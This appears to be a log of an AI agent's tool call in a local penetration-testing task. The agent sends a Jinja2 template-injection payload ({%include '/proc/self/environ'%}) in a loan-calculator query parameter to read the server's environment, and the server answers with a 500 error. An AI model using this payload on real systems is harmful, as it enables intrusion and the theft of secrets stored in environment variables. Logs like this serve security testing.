# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-12
- **Identifier**: inc_proc_environ_auth
- **Call ID**: 3JDRD1KwtpveTXMI9q9uKTgoeIt

## Parameters

Parameter generation took **4.47s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "inc_proc_environ_auth",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%include '/proc/self/environ'%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no"
  },
  "call_expectations": "~5s; expect 500 TemplateNotFound if FileSystemLoader blocks absolute paths, or 200 with environ content if path escape works"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%include '/proc/self/environ'%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (344 bytes):
GET /total_loan_payments?principal=%7B%25include+%27%2Fproc%2Fself%2Fenviron%27%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 177ns, connect: 341.061µs, server: 12.664665ms, total: 13.984095ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-3450121175.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 06:12:22 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
